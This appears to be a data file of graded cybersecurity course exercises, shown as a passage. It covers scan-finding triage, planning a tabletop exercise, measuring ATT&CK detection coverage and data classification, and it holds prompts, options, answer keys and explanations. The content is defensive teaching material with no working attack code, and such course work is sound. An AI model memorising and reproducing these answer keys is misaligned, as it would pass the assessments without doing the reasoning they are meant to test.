          "F1  192.0.2.12:22   OpenSSH 8.9p1 on Ubuntu reported vulnerable. Evidence: banner only. Host package changelog lists the security fix.\nF2  192.0.2.10:445  Missing Windows security updates since October, remote code execution, known to be exploited. Evidence: installed update list (credentialed).\nF3  192.0.2.12:443  Web server flaw reported. Evidence: the reply came from the load balancer, which fronts a different product.\nF4  192.0.2.15      Missing update KB-A. The same missing update produces 14 separate lines on this host.\nF5  192.0.2.15:3389 Remote Desktop flaw reported. Evidence: the vulnerable feature is disabled by policy and a firewall blocks the port from outside the management subnet.",
      },
    ],
    parts: [
      {
        id: "feed",
        kind: "single",
        lesson: 1,
        prompt: "The run record shows the plugin feed was last updated 41 days ago. What does that mean for the report?",
        options: [
          { id: "a", label: "Nothing; the feed only affects the speed of the scan" },
          { id: "b", label: "Newer flaws are missing from the checks, so a clean result cannot be trusted until the feed is updated and the host is scanned again" },
          { id: "c", label: "The report is fully accurate because scanners ignore the feed age" },
          { id: "d", label: "Every finding in the report is a false positive" },
        ],
        answer: "b",
        explanation:
          "Lesson 1: checks (plugins or NVTs) are updated daily, so a scanner with an old feed misses new flaws. Check the last-updated date before a scan and do not trust a clean report from an out-of-date feed.",
      },
      {
        id: "scopechecks",
        kind: "multi",
        lesson: 2,
        prompt: "Compare the run record with the approved scope. Which problems do you report? Choose all that apply.",
        options: [
          { id: "range", label: "198.51.100.0/24 was scanned but is not in the approved scope" },
          { id: "excl", label: "The fragile building controller 192.0.2.250 was not excluded" },
          { id: "window", label: "The scan ran on Tuesday at 10:30, outside the agreed Saturday window" },
          { id: "safe", label: "Safe checks were switched off, but the approved policy has them on" },
          { id: "cred", label: "The scan used a credentialed policy, which is not allowed" },
        ],
        answer: ["range", "excl", "window", "safe"],
        explanation:
          "Lesson 2: scope is the agreed list of targets, exclusions, timing and policy. This run differs on all four: an extra range, a fragile device left in, the wrong time and safe checks off. A credentialed policy is what the scope asks for.",
      },
      {
        id: "creds",
        kind: "table",
        lesson: 3,
        prompt: "For each host, decide how to treat its result in the report.",
        columns: ["Host", "Decision"],
        rows: [
          { id: "h10", label: "192.0.2.10: 4 unauthenticated, 37 authenticated, credential status OK", cells: [{ id: "h10", column: "Decision" }] },
          { id: "h11", label: "192.0.2.11: 4 unauthenticated, 5 authenticated, login failed", cells: [{ id: "h11", column: "Decision" }] },
          { id: "h12", label: "192.0.2.12: 6 unauthenticated, 6 authenticated, credential status OK", cells: [{ id: "h12", column: "Decision" }] },
        ],
        options: [
          { id: "trust", label: "Credentials worked; use the result" },
          { id: "fix", label: "Fix the login (firewall rule, expired password or permission) and rescan before trusting it" },
          { id: "clean", label: "Report the host as nearly clean" },
        ],
        answer: { h10: "trust", h11: "fix", h12: "trust" },
        explanation:
          "Lesson 3: a short authenticated result is only meaningful if the login worked. 192.0.2.11 looks calm only because few checks ran, and it is the finance database. Check credential status per host first.",
      },
      {
        id: "account",
        kind: "single",
        lesson: 3,
        prompt: "The scan account will log in to every server. How should it be set up?",
        options: [
          { id: "a", label: "Reuse the domain administrator account because it always works" },
          { id: "b", label: "A dedicated account used by nothing else, with the least privilege the scan needs, its secret in the scanner's vault, rotated, and an alert when it is used outside scan times" },
          { id: "c", label: "Share one account between the scanner and the backup tool to save effort" },
          { id: "d", label: "Use no account, because unauthenticated scans find the same things" },
        ],
        answer: "b",
        explanation:
          "Lesson 3: the scanning account holds powerful access to every system it logs in to, so treat it as a sensitive credential: dedicated, least privilege, vaulted, rotated and monitored.",
      },
      {
        id: "verdicts",
        kind: "table",
        lesson: 4,
        prompt: "Decide each finding after reading its evidence.",
        columns: ["Finding", "Verdict"],
        rows: [
          { id: "f1", label: "F1: OpenSSH 8.9p1 on 192.0.2.12 (banner only, package changelog shows the fix)", cells: [{ id: "f1", column: "Verdict" }] },
          { id: "f2", label: "F2: missing Windows security updates on 192.0.2.10 (exploited, credentialed evidence)", cells: [{ id: "f2", column: "Verdict" }] },
          { id: "f3", label: "F3: web flaw on 192.0.2.12:443 (reply came from the load balancer)", cells: [{ id: "f3", column: "Verdict" }] },
          { id: "f4", label: "F4: missing update KB-A shown on 14 lines for 192.0.2.15", cells: [{ id: "f4", column: "Verdict" }] },
          { id: "f5", label: "F5: Remote Desktop flaw on 192.0.2.15 (feature disabled by policy, port blocked)", cells: [{ id: "f5", column: "Verdict" }] },
        ],
        options: [
          { id: "backport", label: "False positive: backported fix. Record an exception" },
          { id: "real", label: "Real: validate it and report it as a priority" },
          { id: "wrongdet", label: "False positive: wrong detection. Record an exception and rescan the real host" },
          { id: "group", label: "Real: group the lines into one fix" },
          { id: "comp", label: "Compensating control: record an exception with a reason and review date" },
        ],
        answer: { f1: "backport", f2: "real", f3: "wrongdet", f4: "group", f5: "comp" },
        explanation:
          "Lesson 4: a banner on a distribution package can look old after a backported fix, a proxy or load balancer can answer instead of the real system, and one missing update creates many lines, so group by fix. A flaw that is blocked by a disabled feature and a firewall is handled as a recorded exception, not deleted. F2 is credentialed evidence of an exploited flaw.",
      },
      {
        id: "triageorder",
        kind: "order",
        lesson: 4,
        prompt: "Put the triage steps in order.",
        items: [
          { id: "group", label: "Group the real findings by fix" },
          { id: "sort", label: "Sort by severity and exposure" },
          { id: "quality", label: "Confirm scan quality: scope, feed date, credential status and hosts covered" },
          { id: "fp", label: "Mark false positives as exceptions, with a reason, approver and review date" },
          { id: "validate", label: "Validate the top findings against the evidence" },
        ],
        answer: ["quality", "sort", "validate", "fp", "group"],
        explanation:
          "Lesson 4: confirm scan quality first, then sort by severity and exposure, validate the top findings, record false positives with a reason rather than deleting them, and group what is left by fix.",
      },
      {
        id: "summaryparts",
        kind: "multi",
        lesson: 5,
        prompt: "Choose what belongs in the summary you send to the owner of 192.0.2.10.",
        options: [
          { id: "host", label: "The host, the finding in plain words and why it matters" },
          { id: "fix", label: "The fix and a due date from the patch policy, marked confirmed or reported by scanner" },
          { id: "excluded", label: "A line saying which findings were removed as false positives and that a rescan will confirm the fix" },
          { id: "all", label: "The raw 600-line export of every host in the subnet" },
          { id: "blame", label: "A comment on how careless the team has been about patching" },
        ],
        answer: ["host", "fix", "excluded"],
        explanation:
          "Lesson 5: an owner report is specific and actionable: host, finding, why it matters, fix, due date and confidence, plus what was excluded and when you will rescan. Keep the raw export for analysts and avoid blame. Reports list weaknesses, so share them only with those who need them.",
      },
      {
        id: "closing",
        kind: "single",
        lesson: 5,
        prompt: "The finance owner says F2 is fixed. When do you close the ticket?",
        options: [
          { id: "a", label: "Now, because the owner said so" },
          { id: "b", label: "After a rescan of the host confirms the update is installed" },
          { id: "c", label: "After deleting the finding from the report" },
          { id: "d", label: "Never; findings stay open permanently" },
        ],
        answer: "b",
        explanation:
          "Lesson 5: after owners fix findings, rescan and close the ticket only when the scan confirms it.",
      },
    ],
  },
  {
    path: "cybersecurity",
    module: "tabletop-exercises-and-lessons-learned",
    slug: "run-a-tabletop-exercise",
    ticket: {
      id: "REQ-4062",
      title: "Run a Tabletop Exercise",
      priority: "Normal",
      from: "Helen Cho, Managing Director",
      request:
        "Leadership wants to rehearse a data breach. Prepare a short exercise and record what we should improve.",
      requirements: [
        "Use the evidence on this page: Helen's note, the draft exercise plan and the facilitator's log.",
        "Complete all ten parts. A part counts only when your answer is correct; you can try again as often as you like.",
      ],
    },
    evidence: [
      {
        id: "note",
        title: "Helen's note",
        kind: "email",
        body:
          "Subject: Rehearsing a data breach\n\nHi,\nThe board asked whether we could cope with a breach. We have an incident response plan but nobody has ever used it. I would like a two-hour session next month with the leadership team, IT and the help desk. I am worried it will turn into a show of how good we are, or that people will feel they are being marked. Please set it up so we learn something and so the fixes do not get forgotten.\nThanks, Helen",
      },
      {
        id: "draft",
        title: "Draft exercise plan",
        kind: "note",
        body:
          "Invitees: security team only\nGoals: none written yet\nScenario: a ransomware gang encrypts the file server FILESRV01 (192.0.2.25) after an attacker at 203.0.113.50 logs in with a stolen account\nInjects: all details handed out on a single sheet at the start\nNotes: the facilitator will also take notes\nAfter the session: the facilitator will write the report from memory whenever there is time",
      },
      {
        id: "log",
        title: "Facilitator's log (from a rehearsal run)",
        kind: "table",
        body:
          "Time | Inject / question | Decision / answer | Observation\n08:55 | Who may take FILESRV01 off the network? | IT lead, after calling the director | No deputy is named in the plan\n09:10 | Who tells customers? | \"Probably marketing\" | Nobody holds the communications lead role\n09:25 | Who can approve a payment freeze? | \"I think finance has the number\" | Nobody checked the contact list\n09:40 | How do we reach the IT lead at night? | Mobile number from memory | The contact list has no out-of-hours numbers",
      },
    ],
    parts: [
      {
        id: "why",
        kind: "single",
        lesson: 1,
        prompt: "Helen asks what a tabletop exercise actually tests, and how it is run. Which answer is accurate?",
        options: [
          { id: "a", label: "It is a discussion-based rehearsal that tests people and process using the real plan, with no system attacked or touched." },
          { id: "b", label: "It is a penetration test of the file server that shows whether the firewall holds." },
          { id: "c", label: "It is a full-scale exercise on live systems to prove the backups work." },
          { id: "d", label: "It is a performance review that scores each person on how well they know the plan." },
        ],
        answer: "a",
        explanation:
          "Lesson 1: a tabletop is discussion-based, safe and cheap to repeat. It tests people and process (who decides, who is called, what is written down), not technology, and it is for learning rather than grading.",
      },
      {
        id: "problems",
        kind: "multi",
        lesson: 1,
        prompt: "Which problems in Helen's draft plan should be fixed before the session? Choose all that apply.",
        options: [
          { id: "goals", label: "No goals are written, so there is nothing to measure" },
          { id: "invitees", label: "Only the security team is invited, but a real incident needs managers, legal, communications and a business owner" },
          { id: "notes", label: "The facilitator is also taking the notes" },
          { id: "ip", label: "The scenario uses a documentation address range" },
          { id: "fiction", label: "The scenario describes an incident that has not really happened" },
        ],
        answer: ["goals", "invitees", "notes"],
        explanation:
          "Lessons 1 and 3: write goals first, invite the decision makers, and appoint note-takers separate from the facilitator. Documentation addresses and an invented incident are exactly how a safe exercise should be built.",
      },
      {
        id: "goal",
        kind: "single",
        lesson: 1,
        prompt: "Which is the best exercise goal for this session?",
        options: [
          { id: "a", label: "Test whether we can reach the on-call lead within 15 minutes and who may take a server off the network." },
          { id: "b", label: "Show the board that our plan is good." },
          { id: "c", label: "Improve security." },
          { id: "d", label: "Find out which team member knows the most commands." },
        ],
        answer: "a",
        explanation:
          "Lesson 1: a goal is a specific capability the exercise tests, such as reaching the on-call lead in 15 minutes. \"Improve security\" cannot be measured, proving the plan is good defeats the purpose, and testing command trivia is a gotcha.",
      },
      {
        id: "scenario",
        kind: "multi",
        lesson: 2,
        prompt: "Which changes make the scenario and its injects better? Choose all that apply.",
        options: [
          { id: "timed", label: "Feed in new information in timed injects so decisions develop as in a real incident" },
          { id: "expected", label: "Write the expected action and the goal each inject tests on a timeline (the master scenario events list)" },
          { id: "complication", label: "Add a realistic complication, such as the lead being unreachable" },
          { id: "spare", label: "Keep a spare inject in case the group moves fast, and one to cut if time runs out" },
          { id: "all", label: "Hand out everything at the start so nobody is surprised" },
          { id: "tool", label: "Build the story around a clever exploit so the group is impressed" },
        ],
        answer: ["timed", "expected", "complication", "spare"],
        explanation:
          "Lesson 2: injects are timed, planned on an events list with expected actions and goals, and complications and spare injects keep the exercise realistic and on time. Handing out everything at once removes decisions, and the scenario should centre on decisions, not tools.",
      },
      {
        id: "injects",
        kind: "table",
        lesson: 2,
        prompt: "Match each inject to the goal it tests.",
        columns: ["Inject", "Goal tested"],
        rows: [
          { id: "alert", label: "T+00: the help desk reports files renamed on FILESRV01", cells: [{ id: "alert", column: "Goal tested" }] },
          { id: "login", label: "T+15: an alert shows the same account logged in from 203.0.113.50 overnight", cells: [{ id: "login", column: "Goal tested" }] },
          { id: "press", label: "T+30: a reporter emails the press office asking about a cyber attack", cells: [{ id: "press", column: "Goal tested" }] },
          { id: "backup", label: "T+45: the backup admin says last night's job failed on two servers", cells: [{ id: "backup", column: "Goal tested" }] },
        ],
        options: [
          { id: "detection", label: "Detection and first triage" },
          { id: "scoping", label: "Scoping the incident" },
          { id: "communication", label: "Communication" },
          { id: "recovery", label: "Recovery priorities" },
        ],
        answer: { alert: "detection", login: "scoping", press: "communication", backup: "recovery" },
        explanation:
          "Lesson 2: the example inject plan pairs each inject with a goal: triage for the first report, scoping for the suspicious login, communication for the reporter and recovery for the failed backups.",
      },
      {
        id: "facilitate",
        kind: "multi",
        lesson: 3,
        prompt: "Which are good facilitation practices? Choose all that apply.",
        options: [
          { id: "briefing", label: "Open with a briefing: the goals, the ground rules, and that this is not a test of individuals" },
          { id: "open", label: "Ask open questions such as \"Who needs to approve that?\" and \"Where is that written down?\"" },
          { id: "quiet", label: "Ask quieter participants directly so everyone speaks" },
          { id: "hotwash", label: "Close with a hot wash: one thing that worked and one that did not" },
          { id: "answer", label: "Give the group the right answer when they hesitate" },
          { id: "dominate", label: "Let the most senior person decide so the session is quicker" },
        ],
        answer: ["briefing", "open", "quiet", "hotwash"],
        explanation:
          "Lesson 3: brief first, ask open what, who and how questions, make sure everyone speaks and finish with a hot wash. The facilitator stays neutral rather than solving the problem, and senior voices should not dominate.",
      },
      {
        id: "classify",
        kind: "table",
        lesson: 3,
        prompt: "Classify each line of the facilitator's log as a gap in the plan or an assumption people made without checking.",
        columns: ["Observation", "Type"],
        rows: [
          { id: "deputy", label: "No deputy is named for the IT lead in the plan", cells: [{ id: "deputy", column: "Type" }] },
          { id: "owner", label: "\"Probably marketing\" will tell customers, but nobody holds the communications lead role", cells: [{ id: "owner", column: "Type" }] },
          { id: "number", label: "\"I think finance has the number\" for the payment freeze approver", cells: [{ id: "number", column: "Type" }] },
          { id: "night", label: "The contact list has no out-of-hours numbers", cells: [{ id: "night", column: "Type" }] },
        ],
        options: [
          { id: "gap", label: "Gap: the plan does not cover it" },
          { id: "assumption", label: "Assumption: believed without checking" },
          { id: "worked", label: "Worked as the plan intends" },
          { id: "finding", label: "Not an issue: it matches the written plan" },
        ],
        answer: { deputy: "gap", number: "assumption", owner: "gap", night: "gap" },
        explanation:
          "Lesson 3: gaps are things the plan does not cover (no deputy, no named role, no out-of-hours numbers), while assumptions are things people believed without checking. \"I think finance has the number\" is an assumption: nobody opened the contact list.",
      },
      {
        id: "aar",
        kind: "order",
        lesson: 4,
        prompt: "Put the steps of the after-action review in order.",
        items: [
          { id: "share", label: "Share the short after-action report with attendees and the managers who must fund the fixes" },
          { id: "causes", label: "Find the root cause of each difference and write findings as facts about the process, not people" },
          { id: "meet", label: "Hold the review within a few days, while memories are fresh, using the log from the session" },
          { id: "compare", label: "Compare what was supposed to happen with what actually happened, goal by goal" },
          { id: "rate", label: "Rate findings by impact and effort and recommend actions" },
        ],
        answer: ["meet", "compare", "causes", "rate", "share"],
        explanation:
          "Lesson 4: hold the review soon after, compare the plan with what happened for each goal, find root causes and write blameless findings, rate them by impact and effort, then share a short report. Writing it weeks later from memory is a common mistake.",
      },
      {
        id: "tracker",
        kind: "single",
        lesson: 5,
        prompt: "Which action item is written the way lesson 5 recommends?",
        options: [
          { id: "a", label: "Name a communications lead and a deputy and add them to the on-call contact list. Owner: HR director. Due: 31 January." },
          { id: "b", label: "Improve communications. Owner: the team." },
          { id: "c", label: "Fix the contact list soon." },
          { id: "d", label: "Make people more aware of who to call." },
        ],
        answer: "a",
        explanation:
          "Lesson 5: an action needs a specific, verifiable description, one named owner and a due date. \"The team\" as owner means nobody, and vague actions cannot be checked.",
      },
      {
        id: "close",
        kind: "multi",
        lesson: 5,
        prompt: "How should leadership make sure the improvements actually happen? Choose all that apply.",
        options: [
          { id: "review", label: "Review progress at a regular meeting and escalate overdue items to someone who can unblock them" },
          { id: "plan", label: "Update the incident response plan and contact list, and record the new version and date" },
          { id: "evidence", label: "Close an item only when there is evidence, such as the updated page or a test result" },
          { id: "retest", label: "Retest by reusing the same inject in the next exercise" },
          { id: "said", label: "Close an item as soon as someone says it is done" },
          { id: "once", label: "Treat one exercise as enough" },
        ],
        answer: ["review", "plan", "evidence", "retest"],
        explanation:
          "Lesson 5: track actions at a regular meeting, change the plan itself, close items on evidence and retest later to close the loop. Closing on someone's word, or running a single exercise as a tick-box, are the common mistakes.",
      },
    ],
  },
  {
    path: "cybersecurity",
    module: "mitre-attandck-for-defenders",
    slug: "measure-our-detection-coverage",
    ticket: {
      id: "REQ-4034",
      title: "Measure Our Detection Coverage",
      priority: "Normal",
      from: "Priya Nair, Chief Operating Officer, Northwind Dental Group",
      request:
        "Tell us how well we would spot an attack today. Map our detections to ATT&CK, show the gaps and choose the three to close first.",
      requirements: [
        "Use the evidence on this page: Priya's email, the rule inventory, the data we collect and the threat report summary.",
        "Complete all nine parts. A part counts only when your answer is correct; you can try again as often as you like.",
      ],
    },
    evidence: [
      {
        id: "email",
        title: "Priya's email",
        kind: "email",
        body:
          "Subject: If someone attacked us tomorrow, would we notice?\n\nHi,\nThe board asked me this and I could not answer. The security vendor says we are \"fully covered\" and our dashboard is green. I would like a plain picture: which attacker behaviours we would see, which we would miss, and the three things to fix first. A one-page map the board can read would be ideal. I will also forward the report to our insurer.\nThanks, Priya",
      },
      {
        id: "inventory",
        title: "Rule inventory (SIEM export)",
        kind: "table",
        body:
          "Rule                                              Data used              Last tested\nR1  Many failed logons for one account              Security 4625          2026-09\nR2  Many accounts failing from one source address   Security 4625          never\nR3  Office application starts PowerShell             Sysmon 1               2026-10\nR4  Process opens memory of the Windows credential  not collected          never\n    process (lsass.exe)\nR5  Block list of 40 known malware file names        Endpoint file events   2026-06",
      },
      {
        id: "data",
        title: "What we collect today",
        kind: "table",
        body:
          "Data                                        Collected?   Notes\nSecurity 4625 / 4624 (logons)               Yes          All servers\nSysmon event 1 (process creation)           Yes          Workstations and servers\nSysmon event 10 (process access)            No           Needs a Sysmon config change and testing\nSecurity 4698 (scheduled task created)      No           One audit policy setting in Group Policy\nPowerShell script block logging (4104)      Partly       Servers only; workstations need one Group Policy setting",
      },
      {
        id: "threat",
        title: "Threat report summary (dental sector)",
        kind: "note",
        body:
          "A report about a group that targets dental and healthcare groups lists these techniques, all seen in recent intrusions:\nT1566.001 Spearphishing Attachment, T1059.001 PowerShell, T1053.005 Scheduled Task, T1110.003 Password Spraying, T1003.001 LSASS Memory.\nThe email gateway is rated partial coverage for T1566.001 and is owned by the messaging team.",
      },
    ],
    parts: [
      {
        id: "vocab",
        kind: "table",
        lesson: 1,
        prompt: "Priya's board uses the words loosely. For each ATT&CK item, pick what it is.",
        columns: ["Item", "What it is"],
        rows: [
          { id: "ca", label: "Credential Access", cells: [{ id: "ca", column: "What it is" }] },
          { id: "t1059", label: "T1059 Command and Scripting Interpreter", cells: [{ id: "t1059", column: "What it is" }] },
          { id: "t1110003", label: "T1110.003 Password Spraying", cells: [{ id: "t1110003", column: "What it is" }] },
          { id: "mfa", label: "Multi-factor authentication, listed on a technique page as a way to reduce it", cells: [{ id: "mfa", column: "What it is" }] },
        ],
        options: [
          { id: "tactic", label: "Tactic (the attacker's goal)" },
          { id: "tech", label: "Technique (a method)" },
          { id: "sub", label: "Sub-technique (a specific variant)" },
          { id: "mitigation", label: "Mitigation (a defensive control)" },
          { id: "group", label: "Group (a named set of activity)" },
        ],
        answer: { ca: "tactic", t1059: "tech", t1110003: "sub", mfa: "mitigation" },
        explanation:
          "Lesson 1: a tactic is the goal (the why), a technique is a method (the how) with a T number, a sub-technique adds a suffix such as .003, and a mitigation is a control that reduces a technique. Mixing up tactics and techniques is the first mistake the lesson warns about.",
      },
      {
        id: "dataneed",
        kind: "single",
        lesson: 2,
        prompt: "Look at T1053.005 Scheduled Task in the threat report and the data we collect. What is the honest first finding?",
        options: [
          { id: "a", label: "A logging gap: we do not collect Security 4698, so there is a data gap before there is a detection gap" },
          { id: "b", label: "We are covered, because Sysmon is installed on every host" },
          { id: "c", label: "A detection gap only: write a rule and the data will appear by itself" },
          { id: "d", label: "Nothing to do, because scheduled tasks are only used by administrators" },
        ],
        answer: "a",
        explanation:
          "Lesson 2: a data component is only useful if something collects it. We do not collect event 4698, so no rule could fire. Fixing the audit policy comes before writing the rule. Administrators do use scheduled tasks, but that makes the technique something to examine, not something to ignore.",
      },
      {
        id: "mapping",
        kind: "table",
        lesson: 3,
        prompt: "Map each rule in the inventory to the technique or sub-technique it actually observes.",
        columns: ["Rule", "Technique"],
        rows: [
          { id: "r1", label: "R1: many failed logons for one account", cells: [{ id: "r1", column: "Technique" }] },
          { id: "r2", label: "R2: many accounts failing from one source address", cells: [{ id: "r2", column: "Technique" }] },
          { id: "r3", label: "R3: an Office application starts PowerShell", cells: [{ id: "r3", column: "Technique" }] },
          { id: "r4", label: "R4: a process opens the memory of lsass.exe", cells: [{ id: "r4", column: "Technique" }] },
        ],
        options: [
          { id: "t1110001", label: "T1110.001 Password Guessing" },
          { id: "t1110003", label: "T1110.003 Password Spraying" },
          { id: "t1059001", label: "T1059.001 PowerShell" },
          { id: "t1003001", label: "T1003.001 LSASS Memory" },
          { id: "t1053005", label: "T1053.005 Scheduled Task" },
          { id: "t1566001", label: "T1566.001 Spearphishing Attachment" },
        ],
        answer: { r1: "t1110001", r2: "t1110003", r3: "t1059001", r4: "t1003001" },
        explanation:
          "Lesson 3: map the behaviour a rule observes. Both R1 and R2 use failed logons, but one account failing many times is password guessing, while many accounts failing from one source is password spraying, which is why the lessons count them differently. Mapping to a loosely related technique inflates coverage.",
      },
      {
        id: "rating",
        kind: "table",
        lesson: 3,
        prompt: "Rate honestly how well each technique is covered today, using the inventory and the data table.",
        columns: ["Technique", "Coverage"],
        rows: [
          { id: "spray", label: "T1110.003 Password Spraying (R2, never tested)", cells: [{ id: "spray", column: "Coverage" }] },
          { id: "lsass", label: "T1003.001 LSASS Memory (R4, data not collected)", cells: [{ id: "lsass", column: "Coverage" }] },
          { id: "ps", label: "T1059.001 PowerShell (R3 tested, but no script block logging on workstations)", cells: [{ id: "ps", column: "Coverage" }] },
        ],
        options: [
          { id: "none", label: "None: the rule cannot fire" },
          { id: "untested", label: "Untested: a rule exists but has never been shown to work" },
          { id: "partial", label: "Partial: it catches some procedures and misses others" },
          { id: "good", label: "Good: proven by a recent test" },
        ],
        answer: { spray: "untested", lsass: "none", ps: "partial" },
        explanation:
          "Lesson 3: coverage is not binary. A rule that has never been tested is marked untested, not good. A rule whose data is not collected cannot fire, so coverage is none even though a rule exists. A rule that works on some hosts but is blind on others is partial.",
      },
      {
        id: "honest",
        kind: "multi",
        lesson: 3,
        prompt: "The vendor says the dashboard is \"fully covered\". Which of these are right for the inventory Priya will take to the board? Choose all that apply.",
        options: [
          { id: "evidence", label: "A technique counts as covered only with evidence from our own environment, such as a test result" },
          { id: "version", label: "Record the ATT&CK version used, because techniques are renamed and split between versions" },
          { id: "filename", label: "R5, a block list of 40 file names, maps to very little because it matches a tool name, not a behaviour" },
          { id: "vendor", label: "Mark every technique the vendor lists as good, because the vendor knows its product" },
          { id: "many", label: "Map each rule to every technique it might loosely relate to, so coverage looks complete" },
        ],
        answer: ["evidence", "version", "filename"],
        explanation:
          "Lesson 3: do not count a technique as covered because a vendor claims it, and do not inflate coverage by mapping a rule to every loosely related technique. Map behaviour rather than a file name, and note the ATT&CK version, because mappings drift.",
      },
      {
        id: "overlay",
        kind: "single",
        lesson: 4,
        prompt: "Priya asks: \"If this group attacked us, where would we be blind?\" Which Navigator view answers it?",
        options: [
          { id: "a", label: "A threat layer for the group in the report, overlaid on our detection coverage layer" },
          { id: "b", label: "A detection layer coloured green everywhere a product is installed" },
          { id: "c", label: "A mitigation layer for a different sector" },
          { id: "d", label: "A single colour for the whole matrix, to keep it simple" },
        ],
        answer: "a",
        explanation:
          "Lesson 4: combine layers to ask useful questions. A threat layer for a group that targets your sector, overlaid on your detection layer, shows which of its techniques you would miss. Colouring cells because a product is installed is the mistake the lesson warns about.",
      },
      {
        id: "navigator",
        kind: "multi",
        lesson: 4,
        prompt: "Which are good practice for the coverage layer you will show the board? Choose all that apply.",
        options: [
          { id: "trace", label: "Every coloured cell traces back to a rule that exists and was tested, named in the comment" },
          { id: "scale", label: "Use a simple scale with a legend (0 none, 1 partial, 2 good) and add scores and comments, not colour alone" },
          { id: "internal", label: "Keep the layer inside the organisation, because a detailed coverage map shows an attacker where you are blind" },
          { id: "public", label: "Send the detailed layer to the insurer by public file-sharing link" },
          { id: "once", label: "Make the map once and file it, because the matrix does not change" },
        ],
        answer: ["trace", "scale", "internal"],
        explanation:
          "Lesson 4: a heat-map is a summary, not proof, so every cell must trace to a tested rule. Use a simple scale and do not rely on colour alone. Never publish a detailed coverage map outside the organisation, and keep it updated, because rules, data and ATT&CK itself change. Share a summary with the insurer, not the full layer.",
      },
      {
        id: "gaps",
        kind: "multi",
        lesson: 5,
        prompt: "Choose the three gaps to close first, using the threat report (likelihood), what we collect (feasibility) and the effort noted in the data table.",
        options: [
          { id: "spray", label: "T1110.003 Password Spraying: used by the group, logon data already collected, test and tune R2" },
          { id: "task", label: "T1053.005 Scheduled Task: used by the group, one audit policy setting and one new rule" },
          { id: "ps", label: "T1059.001 PowerShell: used by the group, one Group Policy setting turns on script block logging on workstations" },
          { id: "lsass", label: "T1003.001 LSASS Memory: used by the group and high impact, but needs a Sysmon change tested across all hosts first" },
          { id: "firmware", label: "A technique that appears in no report about our sector and needs specialist vendor tooling" },
        ],
        answer: ["spray", "task", "ps"],
        explanation:
          "Lesson 5: prioritise by likelihood, impact, feasibility and cost. Cheap, high-value gaps used by threats that target you come first, especially where the data is collected or one setting collects it. T1003.001 is important but costs more, so it is the next item on the plan, not forgotten. A technique no threat to you uses comes last, however interesting it is.",
      },
      {
        id: "purple",
        kind: "order",
        lesson: 5,
        prompt: "Put one purple-team step for T1053.005 in order.",
        items: [
          { id: "repeat", label: "Repeat the test to confirm the fix works" },
          { id: "tune", label: "The blue side tunes the rule and fixes any data gap" },
          { id: "run", label: "The red side runs the safe test on the lab server" },
          { id: "agree", label: "Agree the technique, a safe test, the scope and the written permission, and tell the monitoring team" },
          { id: "update", label: "Update the Navigator layer with the result and the test date" },
          { id: "check", label: "The blue side checks whether the alert fired, how long it took and what the logs showed, and records the result" },
        ],
        answer: ["agree", "run", "check", "tune", "repeat", "update"],
        explanation:
          "Lesson 5: agree the scope in advance and tell the people who monitor the systems, run the test only on systems you own or have written permission to test, record whether it was detected, logged but not alerted, or not seen, fix the gap, then run the test again. Update the layer last, with the date, so the map shows only proven coverage.",
      },
    ],
  },
  {
    path: "cybersecurity",
    module: "data-classification-and-loss-prevention",
    slug: "classify-the-company-s-data",
    ticket: {
      id: "REQ-4049",
      title: "Classify the Company's Data",
      priority: "Normal",
      from: "Dana Whitfield, HR Manager",
      request:
        "We do not know where personal and financial data lives. Define labels, find the main stores and set simple handling rules.",
      requirements: [
        "Use the evidence on this page: Dana's note, the data store list and the sample DLP alert.",
        "Complete all eight parts. A part counts only when your answer is correct; you can try again as often as you like.",
      ],
    },
    evidence: [
      {
        id: "note",
        title: "Dana's note",
        kind: "email",
        body:
          "Subject: Where is our sensitive data?\n\nHi,\nAn auditor asked me which systems hold personal and financial data, who is responsible for each, and what the rules are for sharing and deleting it. I could not answer. Everyone just calls everything 'confidential'. I would like a short scheme staff can follow, a list of the main places the data lives, and a first set of rules. Please keep it simple: I do not want ten labels.\nThanks, Dana",
      },
      {
        id: "stores",
        title: "Data store list",
        kind: "table",
        body:
          "Store | What it holds | Notes\nHR share (\\\\fs01\\hr) | Contracts, payroll files, sick notes | Used by the HR team only\nWebsite price list | Published prices | Public page\nStaff handbook | Policies, org chart | On the intranet\nCustomer database | Names, addresses, order history | Run by IT for the sales team\nOld export folder (\\\\fs01\\temp\\exports) | Unknown CSV files from 2021 | Nobody claims it\nNightly backup | Copy of every share above | Kept for 5 years\nSales laptops | Local copies of customer spreadsheets | 30 laptops, no disk encryption noted",
      },
      {
        id: "alert",
        title: "Sample DLP alert",
        kind: "log",
        body:
          "2026-03-04T10:12:45Z  DLP  policy=Outbound-Personal-Data  user=a.khan\naction=LOG  channel=email  recipient=someone@example.net\nmatch=40 rows of names and bank details  source_ip=192.0.2.44  label=Restricted\nmode=monitor",
      },
    ],
    parts: [
      {
        id: "why",
        kind: "single",
        lesson: 1,
        prompt: "Dana asks why labels come before buying any security tool. What is the best answer?",
        options: [
          { id: "a", label: "The label tells you how sensitive the data is, so you can decide who may see it, where it may be stored, whether it needs encryption and how long it is kept" },
          { id: "b", label: "Labelling a file encrypts it automatically" },
          { id: "c", label: "Labels are only needed by regulators and have no effect on controls" },
          { id: "d", label: "Every file should receive the strongest protection, so no labels are needed" },
        ],
        answer: "a",
        explanation:
          "Lesson 1: classification drives decisions, so effort goes where the risk is. It is not encryption: it decides what protection is needed, and encryption is one way to provide it. Treating everything the same either wastes money on public text or under-protects payroll.",
      },
      {
        id: "levels",
        kind: "table",
        lesson: 2,
        prompt: "Choose a label for each kind of data, using a four-level scheme.",
        columns: ["Data", "Label"],
        rows: [
          { id: "prices", label: "Published price list on the website", cells: [{ id: "prices", column: "Label" }] },
          { id: "handbook", label: "Staff handbook and org chart", cells: [{ id: "handbook", column: "Label" }] },
          { id: "contracts", label: "Customer contracts and order history", cells: [{ id: "contracts", column: "Label" }] },
          { id: "payroll", label: "Payroll files with bank details and sick notes", cells: [{ id: "payroll", column: "Label" }] },
        ],
        options: [
          { id: "public", label: "Public" },
          { id: "internal", label: "Internal" },
          { id: "confidential", label: "Confidential" },
          { id: "restricted", label: "Restricted" },
        ],
        answer: { prices: "public", handbook: "internal", contracts: "confidential", payroll: "restricted" },
        explanation:
          "Lesson 2: Public can be shared with anyone, Internal is for staff, Confidential is need-to-know where a leak harms the business or individuals, and Restricted is the most sensitive: bank details and health information belong here. Four labels are simple enough for staff to apply without guessing.",
      },
      {
        id: "owners",
        kind: "table",
        lesson: 2,
        prompt: "Assign a role for each party in relation to the HR share.",
        columns: ["Party", "Role"],
        rows: [
